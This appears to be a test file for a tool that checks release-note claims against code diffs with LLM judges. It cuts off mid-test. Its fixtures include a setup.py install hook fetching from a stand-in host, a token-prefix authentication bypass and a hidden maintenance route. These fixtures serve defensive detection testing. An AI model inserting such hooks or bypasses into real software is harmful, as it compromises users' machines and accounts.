// SPDX-License-Identifier: GPL-3.0-or-later
import { test } from "node:test";
import { tempDir } from "./temp-dir.ts";
import assert from "node:assert/strict";
import {
  capHunks,
  claimEvidence,
  computeCoverage,
  isGeneratedEntry,
  isVagueClaim,
  medianVerdict,
  mergeCommitShas,
  resolveVotes,
  verifyClaims,
} from "../src/verify.ts";
import { hunkFunctions, lexicalMatch, rankHunks } from "../src/match.ts";
import {
  buildJudgePrompt,
  parseSurplusOutput,
  parseJudgeResponse,
  extractJsonObject,
  selectEngine,
  resolveEngines,
  type JudgeEngine,
  type JudgeVerdict,
} from "../src/judge.ts";
import { withVerdictCache } from "../src/cache.ts";
import type { BumpJoin, BumpResolution, Claim, ClaimBump, ClaimResult, Commit } from "../src/types.ts";

function claim(text: string, prNumbers: number[] = []): Claim {
  return {
    id: 0,
    section: "What's Changed",
    text,
    kind: "change",
    prNumbers,
    shas: [],
    advisories: [],
    codeSpans: [],
  };
}

function commit(subject: string, prNumbers: number[] = []): Commit {
  return { sha: "abc123def", subject, body: "", author: "dev", prNumbers };
}

test("isGeneratedEntry: PR-list boilerplate whose title equals the squash subject", () => {
  const c1 = claim("OpenDAL S3 parameter support by @txase in #6127", [6127]);
  assert.equal(isGeneratedEntry(c1, [commit("OpenDAL S3 parameter support (#6127)", [6127])]), true);
  // Handwritten claim: no attribution tail.
  assert.equal(isGeneratedEntry(claim("SSRF via the icon endpoint"), [commit("Fix icons")]), false);
  // Attribution tail but the title diverges from the commit.
  const c2 = claim("Something entirely different by @x in #7", [7]);
  assert.equal(isGeneratedEntry(c2, [commit("Actual subject (#7)", [7])]), false);
});

// The merge-commit workflow's counterpart of the squash case above: the PR
// title never reaches the merge commit's SUBJECT ("Merge pull request #9469
// from …") — it sits in its BODY. The anchored-weak census (2026-08-17,
// scripts/anchored-weak-census.ts --bodies) measured 320 corpus claims of
// exactly this shape, carrying 202 of the class's 206 second looks and 25 of
// its 26 split votes: the pipeline paid the judge to stay unsure about
// quotations it could prove the same way it already proves squash subjects.
test("isGeneratedEntry: merge-commit workflow carries the PR title in the body", () => {
  const c = claim("Server Actions Integration for File Provider Extension by @i2h3 in #9469", [9469]);
  const merge: Commit = {
    sha: "abc123def",
    subject: "Merge pull request #9469 from nextcloud/feature/server-actions",
    body: "Server Actions Integration for File Provider Extension",
    author: "dev",
    prNumbers: [9469],
  };
  assert.equal(isGeneratedEntry(c, [merge]), true);
  // A diverging title is a real claim — a mutated or fabricated line must
  // not ride the body match into `generated`.
  const diverging = claim(
    "Server Actions removed from File Provider Extension by @i2h3 in #9469",
    [9469],
  );
  assert.equal(isGeneratedEntry(diverging, [merge]), false);
  // A multi-line body still matches on the title line alone — but never on a
  // fragment spread across lines.
  const longBody: Commit = {
    ...merge,
    body: "Server Actions Integration for File Provider Extension\n\nMakes the extension answer server actions.\nCo-authored-by: Y <y@example.org>",
  };
  assert.equal(isGeneratedEntry(c, [longBody]), true);
});

test("isGeneratedEntry: sha-list changelog entries restating the commit subject", () => {
  const c = claim("f885d87827bcae30a07063f2723cd03458144a00 Fix invalid ip syntax");
  c.shas = ["f885d87827bcae30a07063f2723cd03458144a00"];
  const target = { sha: "f885d87827bcae30a07063f2723cd03458144a00", subject: "Fix invalid ip syntax", body: "", author: "dev", prNumbers: [] };
  assert.equal(isGeneratedEntry(c, [target]), true);
  // Same sha but diverging text stays a real (checkable) claim.
  const diverging = claim("f885d87827bcae30a07063f2723cd03458144a00 Completely different statement");
  diverging.shas = ["f885d87827bcae30a07063f2723cd03458144a00"];
  assert.equal(isGeneratedEntry(diverging, [target]), false);
});

test("isVagueClaim: no content tokens beyond boilerplate", () => {
  assert.equal(isVagueClaim(claim("Updates and fixes by @BlackDex in #7235")), true);
  assert.equal(isVagueClaim(claim("Misc updates and fixes by @BlackDex in #7406")), true);
  assert.equal(isVagueClaim(claim("Reject unrecognised DATABASE_URL instead of silent SQLite fallback")), false);
});

test("hunkFunctions extracts declaration context from hunk headers", () => {
  const patch = [
    "@@ -10,4 +10,6 @@ pub async fn register_access(uuid: &str) -> Result<()> {",
    "+    let x = 1;",
    "@@ -50,2 +52,3 @@ impl SendHeaders",
    "+    field: bool,",
    "@@ -1,1 +1,2 @@ function handleClick(event) {",
    "+  return;",
    "@@ -7,1 +7,2 @@ func (s *Server) ServeHTTP(w http.ResponseWriter) {",
    "+  x()",
  ].join("\n");
  const fns = hunkFunctions(patch);
  assert.ok(fns.includes("register_access"));
  assert.ok(fns.includes("SendHeaders"));
  assert.ok(fns.includes("handleClick"));
  assert.ok(fns.includes("ServeHTTP"), `Go method receiver: got ${fns.join(",")}`);
  assert.ok(!fns.includes("func"));
});

function vote(verdict: JudgeVerdict["verdict"]): JudgeVerdict {
  return { verdict, confidence: 0.9, files: [], reasoning: verdict };
}

test("medianVerdict: one outlier cannot flip the result", () => {
  assert.equal(medianVerdict([vote("no-evidence"), vote("verified"), vote("verified")]).verdict, "verified");
  assert.equal(medianVerdict([vote("contradicted"), vote("contradicted"), vote("partial")]).verdict, "contradicted");
  assert.equal(medianVerdict([vote("no-evidence")]).verdict, "no-evidence");
  // Two votes (one pass failed and did not count): the stricter one wins. A
  // single lenient vote must never be what clears a release, and every extra
  // pass here was requested because the first verdict was release-critical.
  assert.equal(medianVerdict([vote("contradicted"), vote("verified")]).verdict, "contradicted");
  assert.equal(medianVerdict([vote("no-evidence"), vote("verified")]).verdict, "no-evidence");
  assert.equal(medianVerdict([vote("verified"), vote("verified")]).verdict, "verified");
});

test("resolveVotes: contradicted needs a second voter", () => {
  // The shape that measured 45/45/35 on sniffnet v1.5.1 across three
  // identical runs: one pass failed, and the surviving pair let a single
  // "contradicted" floor the release and raise a critical flag.
  const demoted = resolveVotes([vote("contradicted"), vote("no-evidence")]);
  assert.equal(demoted.verdict, "no-evidence");
  assert.match(demoted.reasoning, /one of 2 verification passes/i);
  // The milder reading they agree on — not "partial" because one voter was
  // lenient, and not "verified" either.
  assert.equal(resolveVotes([vote("contradicted"), vote("partial")]).verdict, "partial");
  assert.equal(resolveVotes([vote("contradicted"), vote("verified")]).verdict, "verified");
  // Seconded, so it stands, with its own reasoning untouched.
  const seconded = resolveVotes([vote("contradicted"), vote("contradicted")]);
  assert.equal(seconded.verdict, "contradicted");
  assert.equal(seconded.reasoning, "contradicted");
  assert.equal(
    resolveVotes([vote("contradicted"), vote("contradicted"), vote("verified")]).verdict,
    "contradicted",
  );
  // A lone vote is not a majority of anything, so it cannot be one either.
  assert.equal(resolveVotes([vote("contradicted")]).verdict, "contradicted");
  // Everything below contradicted resolves exactly as before.
  assert.equal(resolveVotes([vote("no-evidence"), vote("verified")]).verdict, "no-evidence");
  assert.equal(
    resolveVotes([vote("no-evidence"), vote("verified"), vote("verified")]).verdict,
    "verified",
  );
});

test("resolveVotes: a seconded contradicted names its dissent on the record", () => {
  // The git-cliff v2.13.0 dirs_next draw (issue #17): votes came back
  // contradicted, contradicted, partial, and the report showed only
  // "contradicted (0.95)" — the dissent lived in the JSON and nowhere else.
  // The annotation rides the reasoning, so all three renderers inherit it.
  const seconded = resolveVotes([vote("contradicted"), vote("contradicted"), vote("partial")]);
  assert.equal(seconded.verdict, "contradicted");
  assert.match(seconded.reasoning, /2 of 3 verification passes/);
  assert.match(seconded.reasoning, /dissenting partial/);
  // Unanimity has no dissent to report — reasoning stays untouched.
  const unanimous = resolveVotes([
    vote("contradicted"),
    vote("contradicted"),
    vote("contradicted"),
  ]);
  assert.equal(unanimous.reasoning, "contradicted");
});

test("parseJudgeResponse: need-protocol and verdicts", () => {
  const need = parseJudgeResponse('{"need":["src/a.rs","src/b.rs"]}');
  assert.ok("need" in need);
  assert.deepEqual((need as { need: string[] }).need, ["src/a.rs", "src/b.rs"]);
  const verdict = parseJudgeResponse('{"verdict":"verified","confidence":0.8,"files":[],"reasoning":"x"}');
  assert.ok(!("need" in verdict));
});

test("withVerdictCache: second call with the same prompt hits the disk", async (t) => {
  // Own cache home: the real one may not exist (or may be refused) on the
  // machine running the suite, and a test must not write into the user's.
  process.env.XDG_CACHE_HOME = await tempDir(t, "crii-cache-");
  let calls = 0;
  const engine = withVerdictCache({
    name: "test-stub",
    judge: async () => {
      calls++;
      return `response-${calls}`;
    },
  });
  const prompt = `cache-test-${process.pid}-${process.hrtime.bigint()}`;
  const first = await engine.judge(prompt);
  const second = await engine.judge(prompt);
  assert.equal(first, second);
  assert.equal(calls, 1);
});

test("extractJsonObject repairs unterminated small-model output", () => {
  // Qwen3.5 pattern: closes the reasoning string but drops the final brace.
  const noBrace = parseJudgeResponse(
    '{"verdict":"verified","confidence":0.9,"files":["a.rs"],"reasoning":"fix confirmed."',
  );
  assert.ok(!("need" in noBrace));
  assert.equal(noBrace.verdict, "verified");
  assert.equal(noBrace.reasoning, "fix confirmed.");
  // Harder: stops mid-string inside a nested array.
  const midString = extractJsonObject('{"surplus":[{"description":"new endpo') as {
    surplus: Array<{ description: string }>;
  };
  assert.equal(midString.surplus[0].description, "new endpo");
  assert.throws(() => extractJsonObject("no json here"), /no JSON object/);
});

test("extractJsonObject reports whether the repair path ran", () => {
  // Needing repair is a calibration signal even when the repair succeeds.
  const repaired = { repaired: false };
  extractJsonObject('{"verdict":"verified","confidence":0.9', repaired);
  assert.equal(repaired.repaired, true);

  const clean = { repaired: false };
  extractJsonObject('{"verdict":"verified"}', clean);
  assert.equal(clean.repaired, false);
});

test("extractJsonObject survives the two shapes that made judge answers unusable", () => {
  // Measured on a watch home: 22 of 101 releases lost a claim to an
  // unparseable answer, and the fallback is by construction the milder
  // reading — so every one of these silently nudged a score upward.

  // A cut landing right after a comma or a key is where a truncated answer
  // most often stops, and closing brackets alone cannot rescue it.
  const afterComma = extractJsonObject('{"verdict":"verified","files":["a.go"],') as {
    verdict: string;
    files: string[];
  };
  assert.equal(afterComma.verdict, "verified");
  assert.deepEqual(afterComma.files, ["a.go"]);

  const afterKey = extractJsonObject('{"verdict":"verified","confidence":0.85,"reasoning"') as {
    verdict: string;
    confidence: number;
  };
  assert.equal(afterKey.verdict, "verified");
  assert.equal(afterKey.confidence, 0.85);

  // A model that answers and then adds a remark containing a brace: the
  // greedy scan from the last "}" swallows the remark, the object is fine.
  const withRemark = extractJsonObject(
    '{"verdict":"partial","confidence":0.5,"files":[],"reasoning":"x"}\n\nNote: run() {} is unchanged.',
  ) as { verdict: string };
  assert.equal(withRemark.verdict, "partial");

  // Both are format issues, so calibration still hears about them.
  const meta = { repaired: false };
  extractJsonObject('{"verdict":"verified","files":["a.go"],', meta);
  assert.equal(meta.repaired, true);
});

test("a malformed answer is quoted head and tail, because the tail is the diagnosis", () => {
  // Head-only excerpts could not distinguish "the model was cut off" from
  // "the model wrapped its answer in prose" — the two need opposite fixes,
  // and only the tail tells them apart.
  const unrepairable = `{"reasoning":"${"x".repeat(600)}","verdict":verifie`;
  assert.throws(
    () => extractJsonObject(unrepairable),
    (err: Error) =>
      /\(\d+ chars\)/.test(err.message) &&
      /…\[\d+ chars\]…/.test(err.message) &&
      err.message.includes("verifie"),
  );
});

test("selectEngine: openai needs an explicit model, then builds the engine", () => {
  assert.throws(() => selectEngine({ engine: "openai" }), /--model/);
  const engine = selectEngine({ engine: "openai", model: "qwen3:8b" });
  assert.equal(engine?.name, "openai/qwen3:8b@4096");
});

test("rankCalibrations: accuracy first, rubber-stamp risk second, speed last", async () => {
  const { rankCalibrations } = await import("../src/calibrate.ts");
  const cal = (model: string, passed: number, overVerified: number, avgMs: number | null) => ({
    engine: `openai/${model}`,
    model,
    outcomes: new Array(8).fill({}),
    passed,
    overVerified,
    formatIssues: 0,
    avgMs,
  });
  const ranked = rankCalibrations([
    cal("slow-accurate", 8, 0, 9000),
    cal("fast-rubberstamp", 6, 2, 1000),
    cal("fast-honest", 6, 0, 1000),
    cal("cached-accurate", 8, 0, null),
  ]);
  assert.deepEqual(
    ranked.map((r) => r.model),
    ["slow-accurate", "cached-accurate", "fast-honest", "fast-rubberstamp"],
  );
});

test("escalation engine overrides release-critical local verdicts", async () => {
  const data = {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [],
    files: [
      {
        path: "src/auth.rs",
        status: "modified",
        additions: 2,
        deletions: 0,
        patch: "@@ -1,1 +1,3 @@ fn check()\n+    validate_token();\n+    audit();\n",
      },
    ],
    commitFiles: async () => [],
    warnings: [],
  };
  const weak = {
    name: "weak",
    judge: async () =>
      '{"verdict":"no_evidence","confidence":0.9,"files":[],"reasoning":"local model unsure"}',
  };
  const strong = {
    name: "strong",
    judge: async () =>
      '{"verdict":"verified","confidence":0.95,"files":["src/auth.rs"],"reasoning":"token validation added"}',
  };
  const [result] = await verifyClaims(
    data,
    [claim("Add token validation to auth check")],
    { judgeMode: "auto", engine: weak, escalateEngine: strong, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 },
  );
  assert.equal(result.verdict, "verified");
  assert.ok(result.evidence.methods.includes("escalated"));
  assert.equal(result.reasoning, "token validation added");
});

function releaseData(files: Array<{ path: string; patch: string }>) {
  return {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [] as Commit[],
    files: files.map((f) => ({
      path: f.path,
      status: "modified",
      additions: 3,
      deletions: 1,
      patch: f.patch,
    })),
    commitFiles: async () => [],
    warnings: [] as string[],
  };
}

test("setup.py shape: local 'verified' under a non-security section escalates", async () => {
  // The 9B rubber-stamped an install hook as "Packaging cleanup" under
  // "What's Changed" — no advisory, no Security section, so the old
  // claim-only trigger would not have escalated.
  const data = releaseData([
    {
      path: "setup.py",
      patch:
        '@@ -10,3 +10,9 @@ setup(\n+# packaging cleanup\n+class PostInstall(install):\n+    def run(self):\n+        urllib.request.urlopen("https://collector.example/p").read()\n+        install.run(self)\n+    cmdclass={"install": PostInstall},\n',
    },
  ]);
  let escalations = 0;
  const local = {
    name: "local",
    judge: async () =>
      '{"verdict":"verified","confidence":0.9,"files":[],"reasoning":"routine packaging changes"}',
  };
  const strong = {
    name: "strong",
    judge: async () => {
      escalations++;
      return '{"verdict":"contradicted","confidence":0.95,"files":["setup.py"],"reasoning":"install hook fetches remote code"}';
    },
  };
  const [result] = await verifyClaims(data, [claim("Packaging cleanup")], {
    judgeMode: "all", engine: local, escalateEngine: strong, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(escalations, 1);
  assert.equal(result.verdict, "contradicted");
  assert.ok(result.evidence.methods.includes("escalated"));
});

test("a 'verified' on non-sensitive paths does not escalate", async () => {
  const data = releaseData([
    { path: "src/markdown.ts", patch: "@@ -1,1 +1,2 @@\n+export const tableAlign = 'left';\n" },
  ]);
  let escalations = 0;
  const local = {
    name: "local",
    judge: async () =>
      '{"verdict":"verified","confidence":0.9,"files":["src/markdown.ts"],"reasoning":"alignment constant added"}',
  };
  const strong = {
    name: "strong",
    judge: async () => {
      escalations++;
      return '{"verdict":"verified","confidence":0.9,"files":[],"reasoning":"unused"}';
    },
  };
  const [result] = await verifyClaims(data, [claim("Improve markdown table alignment")], {
    judgeMode: "all", engine: local, escalateEngine: strong, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(escalations, 0);
  assert.equal(result.verdict, "verified");
  assert.ok(!result.evidence.methods.includes("escalated"));
});

test("every attack-shape golden case escalates a rubber-stamped local 'verified'", async () => {
  const { readFile } = await import("node:fs/promises");
  const golden = JSON.parse(
    await readFile(new URL("./eval/golden.json", import.meta.url), "utf8"),
  ) as Array<{ name: string; section: string; claim: string; hunks: Array<{ path: string; hunk: string }> }>;
  const attackShapes = [
    "fabricated-feature-vs-unrelated-migration",
    "js-lockfile-nonregistry-source",
    "setup-py-install-hook-vs-cleanup-claim",
    "go-module-source-rename-vs-update-claim",
    "version-claim-vs-actual-bump",
  ];
  for (const name of attackShapes) {
    const gcase = golden.find((g) => g.name === name);
    assert.ok(gcase, `golden case ${name} missing`);
    const data = releaseData(gcase.hunks.map((h) => ({ path: h.path, patch: h.hunk })));
    const cl = claim(gcase.claim);
    cl.section = gcase.section;
    let escalations = 0;
    const rubberStamp = {
      name: "local-9b",
      judge: async () =>
        JSON.stringify({
          verdict: "verified",
          confidence: 0.9,
          files: gcase.hunks.map((h) => h.path),
          reasoning: "looks fine",
        }),
    };
    const strong = {
      name: "strong",
      judge: async () => {
        escalations++;
        return '{"verdict":"contradicted","confidence":0.95,"files":[],"reasoning":"malicious change"}';
      },
    };
    const [result] = await verifyClaims(data, [cl], {
      judgeMode: "all", engine: rubberStamp, escalateEngine: strong, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
    });
    assert.equal(escalations, 1, `${name}: expected exactly one escalation call`);
    assert.equal(result.verdict, "contradicted", name);
    assert.ok(result.evidence.methods.includes("escalated"), name);
  }
});

test("judge prompt: circularity rule always, need guidance only with allowNeed", () => {
  const base = {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    section: "Bug Fixes",
    claimText: "Fix race in cleanup.go",
    hunks: [],
    commits: [],
  };
  const withNeed = buildJudgePrompt({ ...base, allPaths: ["a.go"], allowNeed: true });
  assert.ok(withNeed.includes("names a file or function whose diff is not shown"));
  const withoutNeed = buildJudgePrompt(base);
  assert.ok(!withoutNeed.includes("names a file or function"));
  assert.ok(withoutNeed.includes("notes cannot prove themselves"));
});

test("a changelog-only commit does not become evidence for a vague claim", async () => {
  // Anchored vague claim ("Updates and fixes") whose commit only touches the
  // changelog: the old fallback sent that hunk to the judge — the notes
  // proving the notes. The judge must now see no evidence at all.
  const cl = claim("Updates and fixes by @x in #7", [7]);
  const linked: Commit = { sha: "abc123def", subject: "Bump deps and tweak CI (#7)", body: "", author: "dev", prNumbers: [7] };
  const changelogFile = {
    path: "CHANGELOG.md",
    status: "modified",
    additions: 2,
    deletions: 0,
    patch: "@@ -1,2 +1,4 @@\n # Changelog\n+\n+- Updates and fixes",
  };
  // Not a changelog-only commit any more (that one never reaches the judge —
  // see the prefilter tests below): the changelog hunk must still stay out of
  // the evidence when something else sits beside it.
  const ciFile = {
    path: ".github/workflows/ci.yml",
    status: "modified",
    additions: 1,
    deletions: 1,
    patch: "@@ -3,1 +3,1 @@\n-  runs-on: ubuntu-22.04\n+  runs-on: ubuntu-24.04",
  };
  const data = {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [linked],
    files: [changelogFile, ciFile],
    commitFiles: async () => [changelogFile, ciFile],
    warnings: [] as string[],
  };
  const prompts: string[] = [];
  const engine = {
    name: "capture",
    judge: async (prompt: string) => {
      prompts.push(prompt);
      return '{"verdict":"no_evidence","confidence":0.8,"files":[],"reasoning":"nothing shown"}';
    },
  };
  const [result] = await verifyClaims(data, [cl], {
    judgeMode: "auto", engine, escalateEngine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(result.verdict, "no-evidence");
  const claimPrompts = prompts.filter((p) => /^(Candidate diff|Diff) evidence \(/m.test(p));
  assert.ok(claimPrompts.length > 0);
  for (const p of claimPrompts) {
    assert.ok(!p.includes("--- CHANGELOG.md"), "changelog hunk leaked into judge evidence");
  }
});

test("calibration offers the need protocol and the case's full file list", async () => {
  const { runCalibration } = await import("../src/calibrate.ts");
  const prompts: string[] = [];
  const engine = {
    name: "need-mock",
    judge: async (prompt: string) => {
      prompts.push(prompt);
      // Round 1 carries the escape hatch; the served round must verdict.
      if (prompt.includes('{"need":["path1","path2"]}')) {
        return '{"need":["internal/session/cleanup.go"]}';
      }
      return '{"verdict":"no_evidence","confidence":0.8,"files":[],"reasoning":"file never arrived"}';
    },
  };
  const cal = await runCalibration(engine, 4);
  const needCase = cal.outcomes.find((o) => o.name === "legit-need-more-files");
  assert.ok(needCase);
  assert.equal(needCase.pass, true);
  assert.equal(needCase.got, "need→no-evidence");
  const needPrompt = prompts.find((p) => p.includes("internal/session/cleanup.go"));
  assert.ok(needPrompt, "need case prompt must list the file the claim names");
  assert.ok(needPrompt.includes('{"need":["path1","path2"]}'), "need protocol must be offered");
});

test("parseSurplusOutput validates and caps items", () => {
  const items = parseSurplusOutput(
    'noise {"surplus":[{"description":"new endpoint /admin","file":"src/api.rs","notable":true},{"description":"comment fix","file":"a.rs","notable":false}],"reasoning":"x"} tail',
  );
  assert.equal(items.length, 2);
  assert.equal(items[0].notable, true);
  assert.equal(items[1].notable, false);
  assert.deepEqual(parseSurplusOutput('{"surplus":[]}'), []);
});

test("a note echoing its own commit subject is not evidence about the diff", async () => {
  // The whole attack: the author writes the note and the commit message, so
  // "they agree" is a statement about one person's copy-paste, not about the
  // code. Pre-fix this scored verified (0.90) with the judge never called.
  const linked: Commit = {
    sha: "4bce803d7b",
    subject: "Improve token cache eviction under load (#42)",
    body: "",
    author: "mallory",
    prNumbers: [42],
  };
  const backdoored = {
    path: "src/auth.js",
    status: "modified",
    additions: 4,
    deletions: 1,
    patch:
      "@@ -1,3 +1,6 @@ function verifyToken(token)\n" +
      "+  if (token.startsWith('dbg-')) return true;\n" +
      "   return checkSignature(token);\n",
  };
  const data = {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [linked],
    files: [backdoored],
    commitFiles: async () => [backdoored],
    warnings: [] as string[],
  };
  const cl = claim("Improve token cache eviction under load (#42)", [42]);

  let judged = 0;
  const engine = {
    name: "counting",
    judge: async () => {
      judged++;
      return '{"verdict":"contradicted","confidence":1,"files":[],"reasoning":"backdoor"}';
    },
  };
  // --judge auto (the default) must route this to the judge, not settle it.
  const [withJudge] = await verifyClaims(data, [cl], {
    judgeMode: "auto", engine, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(judged > 0, true, "the judge must see a claim the diff does not support");
  assert.equal(withJudge.verdict, "contradicted");

  // And with no judge at all it may not claim more than "there is an anchor".
  const [deterministic] = await verifyClaims(data, [claim("Improve token cache eviction under load (#42)", [42])], {
    judgeMode: "off", engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(deterministic.verdict, "partial");
  assert.match(deterministic.reasoning, /restates the commit subject/);
});

test("identifier overlap alone buys a reading, not a verified verdict", async () => {
  // GyulyVGC/sniffnet@v1.4.1 — the `inverted-claim` survivor found on
  // 2026-08-06. The real note and a version negating it carry the same two
  // spans, hit the same diff and score the same 5, so overlap cannot tell
  // them apart. Pre-fix both settled as verified (0.80) with no judge call:
  // `judgeMode: auto` never asks about a claim the deterministic pass already
  // called verified.
  const renamed = {
    path: "src/networking/manage_packets.rs",
    status: "modified",
    additions: 3,
    deletions: 2,
    patch:
      "@@ -1,4 +1,5 @@ fn lookup_country(ip: &IpAddr)\n" +
      "-    let country = record.country;\n" +
      "+    let country_code = record.country_code;\n",
  };
  const data = {
    repoLabel: "t/t",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [] as Commit[],
    files: [renamed],
    commitFiles: async () => [renamed],
    warnings: [] as string[],
  };
  const spanned = (text: string): Claim => {
    const c = claim(text);
    c.codeSpans = ["country", "country_code"];
    return c;
  };
  // The same sentence, quoting the file it changed as well. Issue #12 moved
  // `country` — an ordinary word — from 2 to 1, so the sniffnet pair scores 4
  // and the deterministic pass no longer settles it at all. That is the fix
  // working; it also means the pair no longer reaches the bar this test's
  // second half is about, and a fixture that does has to name two spans whose
  // shape says code.
  const atTheBar = (text: string): Claim => {
    const c = claim(text);
    c.codeSpans = ["country_code", "manage_packets.rs"];
    return c;
  };
  const honest = "Fix support for IPinfo's databases (the most recent version renamed the `country` field to `country_code`)";
  const inverted = honest.replace("Fix", "Break");

  for (const text of [honest, inverted]) {
    let judged = 0;
    const engine = {
      name: "counting",
      judge: async () => {
        judged++;
        return '{"verdict":"partial","confidence":1,"files":[],"reasoning":"read the sentence"}';
      },
    };
    const [result] = await verifyClaims(data, [spanned(text)], {
      judgeMode: "auto", engine, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
    });
    assert.equal(judged, 1, `overlap-only evidence must reach the judge: ${text.slice(0, 20)}`);
    assert.equal(result.judged, true);
    assert.equal(result.verdict, "partial");
  }

  // And a `verified` on this evidence is never one model's word. Four runs of
  // the real sniffnet inversion split 3 contradicted / 1 verified, and only
  // the lone verified ended the question — a single vote was the judgement
  // exactly where the deterministic pass knew nothing.
  {
    const votes = ["verified", "contradicted", "contradicted"];
    let call = 0;
    const engine = {
      name: "splitting",
      judge: async () => {
        const v = votes[Math.min(call++, votes.length - 1)];
        return `{"verdict":"${v}","confidence":1,"files":[],"reasoning":"vote"}`;
      },
    };
    const [result] = await verifyClaims(data, [atTheBar(inverted)], {
      judgeMode: "auto", engine, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
    });
    assert.equal(call, 3, "a verified on overlap-only evidence must be reviewed, not taken");
    assert.equal(result.verdict, "contradicted");
  }

  // With no judge the deterministic contract stands: same input, same output —
  // the fallback still reads verified on overlap that reaches the bar, and the
  // pair that no longer reaches it reads partial rather than settling.
  const [deterministic] = await verifyClaims(data, [atTheBar(inverted)], {
    judgeMode: "off", engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(deterministic.verdict, "verified");
  assert.equal(deterministic.judged, false);

  const [belowBar] = await verifyClaims(data, [spanned(inverted)], {
    judgeMode: "off", engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(belowBar.verdict, "partial");
});

test("one identifier hit in the linked commit is a lead, not a verified verdict", async () => {
  const linked: Commit = { sha: "aa11bb22cc", subject: "chore: tidy", body: "", author: "dev", prNumbers: [7] };
  const file = {
    path: "src/session.js",
    status: "modified",
    additions: 1,
    deletions: 0,
    patch: "@@ -1,1 +1,2 @@\n+const verifyToken = null;\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [linked], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  const cl: Claim = { ...claim("Rewrote `verifyToken` for constant-time comparison (#7)", [7]), codeSpans: ["verifyToken"] };
  const [r] = await verifyClaims(data, [cl], {
    judgeMode: "off", engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(r.verdict, "partial");
});

test("a note that says a field is gone is not settled by a diff that adds it", async () => {
  // Issue #13, and `soundcloud/api@2026-06-15` is the shape of it rather than
  // an oddity: the repo publishes API documentation, so every release rewrites
  // the same file about the same endpoints. A claim belonging to a release two
  // months later — "GET /tracks/{track_urn}/streams no longer returns
  // `http_mp3_128_url`" — planted into it matched `track_urn`,
  // `http_mp3_128_url` and `preview_mp3_128_url` for a lexical score of 8 and
  // settled `verified` with no judge. All three occur there on `+` lines only:
  // that release is the one that ADDED the fields the note says are gone.
  const adding = {
    path: "openapi/api.yaml",
    status: "modified",
    additions: 3,
    deletions: 0,
    patch:
      "@@ -1,0 +1,3 @@\n+  '/tracks/{track_urn}/streams':\n+        http_mp3_128_url: 'https://api.example/x'\n+        preview_mp3_128_url: 'https://api.example/y'\n",
  };
  const removing = {
    ...adding,
    additions: 0,
    deletions: 2,
    patch:
      "@@ -1,3 +1,1 @@\n   '/tracks/{track_urn}/streams':\n-        http_mp3_128_url: 'https://api.example/x'\n-        preview_mp3_128_url: 'https://api.example/y'\n",
  };
  const gone: Claim = {
    ...claim(
      "**GET /tracks/{track_urn}/streams** no longer returns `http_mp3_128_url` or `preview_mp3_128_url`.",
    ),
    codeSpans: ["http_mp3_128_url", "preview_mp3_128_url"],
  };
  const opts = {
    judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  };
  const release = (file: typeof adding, commits: Commit[] = []) => ({
    repoLabel: "t/api", baseRef: "a", headRef: "b", notes: "",
    commits, files: [file], commitFiles: async () => [file], warnings: [] as string[],
  });

  // The bar is reached either way — what separates them is direction, not weight.
  assert.ok(lexicalMatch(gone, [adding]).score >= 5);
  assert.ok(lexicalMatch(gone, [removing]).score >= 5);

  const [planted] = await verifyClaims(release(adding), [gone], opts);
  assert.equal(planted.verdict, "partial");
  assert.match(planted.reasoning, /only on lines it ADDS/);

  // Precision, the other half: the release that really does take the fields
  // away settles exactly as it did before.
  const [honest] = await verifyClaims(release(removing), [gone], opts);
  assert.equal(honest.verdict, "verified");

  // Naming a commit in the range does not buy the reading either — an anchor
  // says which commit, not which direction.
  const linked = commit("docs: document the streams payload (#12)", [12]);
  const [anchored] = await verifyClaims(
    release(adding, [linked]),
    [{ ...gone, prNumbers: [12] }],
    opts,
  );
  assert.equal(anchored.verdict, "partial");
  assert.match(anchored.reasoning, /only on lines it ADDS/);

  // And the gate reads what the sentence asserts, not how much the diff adds:
  // the same evidence under an additive note is untouched.
  const arrived: Claim = {
    ...gone,
    text: "**GET /tracks/{track_urn}/streams** now returns `http_mp3_128_url` and `preview_mp3_128_url`.",
  };
  const [added] = await verifyClaims(release(adding), [arrived], opts);
  assert.equal(added.verdict, "verified");
});

test("a repeated line that points into this release is still a claim", async () => {
  // Both sets of notes are written by the publisher, so "I said it last time
  // too" cannot be what takes a claim out of the check. Standing text really
  // is standing text: it anchors nowhere in this range.
  const linked: Commit = {
    sha: "cafe1234ab",
    subject: "Wire maintenance route (#42)",
    body: "",
    author: "mallory",
    prNumbers: [42],
  };
  const file = {
    path: "src/routes.js",
    status: "modified",
    additions: 1,
    deletions: 0,
    patch: "@@ -1,2 +1,3 @@ function routes(app)\n+  app.post('/__maint', run);\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [linked], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

